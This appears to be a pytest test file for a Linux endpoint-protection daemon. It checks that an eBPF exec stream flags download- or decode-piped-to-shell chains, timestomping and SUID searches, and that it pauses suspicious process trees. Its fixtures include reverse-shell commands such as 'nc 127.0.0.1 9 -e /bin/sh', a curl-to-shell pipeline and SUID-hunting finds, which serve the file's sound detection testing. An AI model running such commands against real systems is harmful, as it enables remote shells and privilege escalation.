"""eBPF exec stream: protocol client, short-lived pipelines, context signals."""
# ruff: noqa: S108 - /tmp and /dev/shm paths here are fixtures being *recognized*, not used

from __future__ import annotations

import os
import signal
import subprocess
import sys
import time
from pathlib import Path

import pytest

from aegisx_api.protect.config import ProtectConfig
from aegisx_api.protect.daemon import Guardian, Popups, read_events
from aegisx_api.protect.execstream import ExecEvent, ExecStream
from aegisx_api.protect.procscan import ProcInfo, context_findings, is_bare_shell, pipe_feeder


@pytest.fixture(autouse=True)
def isolated_home(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    for name in ("XDG_CONFIG_HOME", "XDG_STATE_HOME", "XDG_DATA_HOME"):
        monkeypatch.setenv(name, str(tmp_path / name.lower()))
    return tmp_path


FAKE_HELPER = r'''#!{python}
import json, os, socket, struct, time, uuid
sock = socket.socket(fileno=int(os.environ["AEGISX_HELPER_FD"]))
H = struct.Struct(">4sHHI")
session, boot = str(uuid.uuid4()), str(uuid.uuid4())
def send(kind, payload):
    body = json.dumps(payload, sort_keys=True, separators=(",", ":")).encode()
    sock.send(H.pack(b"AGXR", 1, kind, len(body)) + body)
send(1, {{"helper_version": "test", "boot_id": boot, "session_id": session,
          "supported_hooks": ["sched_process_fork", "sched_process_exec", "sched_process_exit"]}})
for seq, argv in enumerate([["base64", "-d"], ["sh"]], start=1):
    send(3, {{"session_id": session, "sequence": seq, "boot_id": boot, "pid": 900 + seq,
              "tgid": 900 + seq, "parent_tgid": 900, "uid": 1000, "comm": argv[0],
              "process_start_boottime_ns": 1000, "event_boottime_ns": 2000,
              "executable": "/usr/bin/" + argv[0], "command_line": argv}})
sock.settimeout(5)
ack = sock.recv(1024)
open(os.environ.get("ACK_FILE", "/dev/null"), "wb").write(ack)
time.sleep(2)
'''


def test_exec_stream_speaks_the_helper_protocol(tmp_path: Path) -> None:
    helper = tmp_path / "fake-helper"
    helper.write_text(FAKE_HELPER.format(python=sys.executable))
    helper.chmod(0o755)
    stream = ExecStream(helper)
    assert stream.start(), stream.error
    try:
        events = [stream.events.get(timeout=5) for _ in range(2)]
    finally:
        stream.close()
    assert [e.argv for e in events] == [("base64", "-d"), ("sh",)]
    assert {e.ppid for e in events} == {900} and events[0].pid == 901


def test_missing_helper_falls_back_cleanly(tmp_path: Path) -> None:
    stream = ExecStream(tmp_path / "no-such-helper")
    assert not stream.start() and stream.error


# ---- pipelines seen from outside ----
def _guardian() -> Guardian:
    popups = Popups(enabled=False)
    shown: list[dict[str, object]] = []
    popups.show = lambda title, body, **kw: shown.append({"title": title, **kw}) or False  # type: ignore[method-assign]
    guardian = Guardian(ProtectConfig(watch_dirs=[], temp_dirs=[]).validate(), popups=popups,
                        verbose=False)
    guardian.shown = shown  # type: ignore[attr-defined]
    return guardian


def _event(pid: int, argv: list[str], ppid: int = 4242) -> ExecEvent:
    return ExecEvent(pid=pid, ppid=ppid, uid=1000, executable="/usr/bin/" + argv[0],
                     argv=tuple(argv), start_boottime_ns=10**9, event_monotonic=time.monotonic())


@pytest.mark.parametrize("order", ["feeder-first", "shell-first"])
@pytest.mark.parametrize(("feeder", "rule"), [
    (["base64", "-d"], "PIPE_DECODE_TO_SHELL"),
    (["curl", "-fsSL", "http://example.invalid/x"], "PIPE_DOWNLOAD_TO_SHELL"),
])
def test_decode_or_download_piped_into_a_shell(order: str, feeder: list[str], rule: str) -> None:
    guardian = _guardian()
    events = [_event(999901, feeder), _event(999902, ["sh"])]
    for event in events if order == "feeder-first" else events[::-1]:
        guardian.handle_exec(event)
    alerts = guardian.shown  # type: ignore[attr-defined]
    assert len(alerts) == 1
    ctx = alerts[0]["context"]
    assert ctx["kind"] == "process-done" and rule in ctx["rules"]  # it already finished
    assert "đã chạy xong" in str(ctx["details"])
    assert not {"freeze", "kill"} & set(alerts[0]["actions"])  # nothing left to stop


def test_no_pipeline_for_encoding_or_unrelated_processes() -> None:
    guardian = _guardian()
    guardian.handle_exec(_event(999911, ["base64"]))  # encoding, not decoding
    guardian.handle_exec(_event(999912, ["sh"]))
    guardian.handle_exec(_event(999913, ["base64", "-d"], ppid=1111))
    guardian.handle_exec(_event(999914, ["sh"], ppid=2222))  # different parent
    assert guardian.shown == []  # type: ignore[attr-defined]


def test_bare_shell_and_feeder_shapes() -> None:
    assert is_bare_shell(["sh"]) and is_bare_shell(["/bin/bash", "-s"])
    assert not is_bare_shell(["sh", "script.sh"]) and not is_bare_shell(["bash", "-c", "x"])
    assert pipe_feeder(["base64", "--decode"]) and pipe_feeder(["xxd", "-r", "-p"])
    assert pipe_feeder(["base64", "file"]) is None and pipe_feeder(["ls"]) is None


# ---- context signals: recorded, never a popup ----
def _info(argv: list[str], cwd: str = "/") -> ProcInfo:
    return ProcInfo(1, 1, 1000, 1, "/usr/bin/" + argv[0], argv, cwd)


@pytest.mark.parametrize(("argv", "rule"), [
    (["touch", "-t", "202001010000", "/tmp/x"], "CONTEXT_TIMESTOMP"),
    (["touch", "-r", "/etc/passwd", "/tmp/x"], "CONTEXT_TIMESTOMP"),
    (["find", "/", "-perm", "-4000"], "CONTEXT_SUID_SEARCH"),
    (["find", "/usr", "-perm", "-u=s", "-type", "f"], "CONTEXT_SUID_SEARCH"),
    (["sh", "/dev/shm/x.sh"], "PROC_SCRIPT_FROM_SHM"),
])
def test_context_signals(argv: list[str], rule: str) -> None:
    assert rule in {f.rule_id for f in context_findings(_info(argv))}


@pytest.mark.parametrize("argv", [
    ["touch", "notes.txt"], ["find", ".", "-name", "*.py"], ["find", "/", "-perm", "644"],
    ["bash", "/home/u/run.sh"],
])
def test_ordinary_commands_have_no_context_signal(argv: list[str]) -> None:
    assert context_findings(_info(argv)) == []


def test_context_only_is_recorded_without_a_question() -> None:
    guardian = _guardian()
    guardian.handle_exec(_event(999921, ["touch", "-t", "202001010000", "/tmp/a"]))
    guardian.handle_exec(_event(999922, ["touch", "-t", "202001010000", "/tmp/a"]))
    shown = guardian.shown  # type: ignore[attr-defined]
    assert [s["urgency"] for s in shown] == ["low"]  # one small notice, nothing to answer
    noted = [e for e in read_events() if e["kind"] == "process_noted"]
    assert len(noted) == 1 and noted[0]["findings"][0]["rule"] == "CONTEXT_TIMESTOMP"


STRICT_HELPER = r'''#!{python}
import json, os, socket, struct, sys, time, uuid
sock = socket.socket(fileno=int(os.environ["AEGISX_HELPER_FD"]))
H = struct.Struct(">4sHHI")
session, boot = str(uuid.uuid4()), str(uuid.uuid4())
def send(kind, payload):
    body = json.dumps(payload, sort_keys=True, separators=(",", ":")).encode()
    sock.send(H.pack(b"AGXR", 1, kind, len(body)) + body)
send(1, {{"helper_version": "t", "boot_id": boot, "session_id": session,
          "supported_hooks": ["sched_process_fork", "sched_process_exec", "sched_process_exit"]}})
send(3, {{"session_id": session, "sequence": 1, "boot_id": boot, "pid": 5, "tgid": 5,
          "parent_tgid": 1, "uid": 0, "comm": "x", "process_start_boottime_ns": 1,
          "event_boottime_ns": 2, "executable": "/x", "command_line": ["x"]}})
last, end = 0, time.monotonic() + 3.0
sock.settimeout(0.2)
while time.monotonic() < end:  # a quiet machine: nothing new for 3 s
    try:
        data = sock.recv(4096)
    except TimeoutError:
        continue
    seq = json.loads(data[H.size:])["sequence"]
    if seq <= last:
        sys.exit(3)  # the real helper refuses a repeated ACK and exits
    last = seq
'''


def test_quiet_machine_does_not_kill_the_stream(tmp_path: Path) -> None:
    """Regression: re-ACKing the same sequence made the real helper exit."""
    helper = tmp_path / "strict-helper"
    helper.write_text(STRICT_HELPER.format(python=sys.executable))
    helper.chmod(0o755)
    stream = ExecStream(helper)
    assert stream.start(), stream.error
    try:
        stream.events.get(timeout=5)
        time.sleep(2.5)
        assert stream.error is None and stream.running
        assert stream._proc is not None and stream._proc.wait(timeout=5) == 0  # never exit(3)
    finally:
        stream.close()


# ---- the reflex: stop first, explain after, never leave anything stopped silently ----
def _live_event(argv: list[str]) -> tuple[subprocess.Popen[bytes], ExecEvent]:
    proc = subprocess.Popen(argv, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,  # noqa: S603
                            stderr=subprocess.DEVNULL, start_new_session=True)
    time.sleep(0.2)
    return proc, ExecEvent(pid=proc.pid, ppid=os.getpid(), uid=os.geteuid(),
                           executable="/usr/bin/" + argv[0], argv=tuple(argv),
                           start_boottime_ns=10**9, event_monotonic=time.monotonic())


def _state(pid: int, want: str) -> str:
    end = time.monotonic() + 3
    while True:
        state = Path(f"/proc/{pid}/stat").read_text().rpartition(")")[2].split()[0]
        if state in want or time.monotonic() > end:
            return state
        time.sleep(0.01)


@pytest.mark.parametrize(("payload", "paused"), [
    ("sleep 20; : bash -i '>&' x; nc 127.0.0.1 9 -e /bin/sh", True),
    ("sleep 20; echo done", False),
])
def test_reflex_pauses_only_critical_programs(payload: str, paused: bool) -> None:
    guardian = _guardian()
    proc, event = _live_event(["bash", "-c", payload])
    try:
        assert guardian.pause_at_once(event) is paused
        assert _state(proc.pid, "T" if paused else "S") == ("T" if paused else "S")
        guardian.handle_exec(event)
        guardian.release_unconfirmed(event)  # confirmed by the full look: stays paused
        assert _state(proc.pid, "T" if paused else "S") == ("T" if paused else "S")
        assert len(guardian.shown) == int(paused)  # type: ignore[attr-defined]
        assert guardian.fast_paused == {}
    finally:
        os.killpg(proc.pid, signal.SIGKILL)
        proc.wait()


def test_reflex_pause_is_undone_when_not_confirmed() -> None:
    guardian = _guardian()
    proc, event = _live_event(["bash", "-c", "sleep 20; nc 127.0.0.1 9 -e /bin/sh"])
    try:
        assert guardian.pause_at_once(event) and _state(proc.pid, "T") == "T"
        guardian.release_unconfirmed(event)  # e.g. the main loop failed on this event
        assert _state(proc.pid, "S") == "S"
    finally:
        os.killpg(proc.pid, signal.SIGKILL)
        proc.wait()


def test_monitor_mode_has_no_reflex() -> None:
    guardian = _guardian()
    guardian.responder.arm = False
    proc, event = _live_event(["bash", "-c", "sleep 20; nc 127.0.0.1 9 -e /bin/sh"])
    try:
        assert not guardian.pause_at_once(event) and _state(proc.pid, "S") == "S"
    finally:
        os.killpg(proc.pid, signal.SIGKILL)
        proc.wait()


def test_truncated_kernel_argv_still_matches_the_live_process() -> None:
    from aegisx_api.protect.daemon import _same_program

    info = _info(["bash", "-c", "x" * 5000])
    assert _same_program(info, _event(1, ["bash", "-c", "x" * 2000]))
    assert not _same_program(info, _event(1, ["bash", "-c", "y"]))
    assert not _same_program(info, _event(1, ["bash", "-c", "x" * 5000, "more"]))


@pytest.mark.parametrize("kill", [False, True])
def test_pause_release_and_end_cover_the_whole_process_tree(kill: bool) -> None:
    """`mkfifo … | sh -i | nc …`: stopping only the parent left its children running."""
    from aegisx_api.protect.daemon import FrozenStore, thaw_process

    guardian = _guardian()
    proc, event = _live_event(["bash", "-c", "sleep 21 | (sleep 22; :) & nc 127.0.0.1 9 -e "
                                             "/bin/sh; sleep 23; :"])

    def tree() -> list[int]:
        pids, queue = [], [proc.pid]
        while queue:
            pids.append(queue.pop())
            queue += map(int, Path(f"/proc/{pids[-1]}/task/{pids[-1]}/children").read_text()
                         .split())
        return pids

    members = tree()
    assert len(members) >= 4
    try:
        assert guardian.pause_at_once(event)
        assert [_state(p, "T") for p in members] == ["T"] * len(members)
        guardian.handle_exec(event)
        guardian.release_unconfirmed(event)
        assert [_state(p, "T") for p in members] == ["T"] * len(members)
        assert thaw_process(proc.pid, kill=kill) == ("killed" if kill else "released")
        if kill:
            proc.wait(timeout=3)
            end = time.monotonic() + 3
            while any(Path(f"/proc/{p}").exists() for p in members) and time.monotonic() < end:
                time.sleep(0.02)
            assert not [p for p in members if Path(f"/proc/{p}").exists()]
        else:
            assert [_state(p, "S") for p in members] == ["S"] * len(members)
        assert FrozenStore().load() == {}
    finally:
        try:
            os.killpg(proc.pid, signal.SIGKILL)
        except ProcessLookupError:
            pass
        proc.wait()
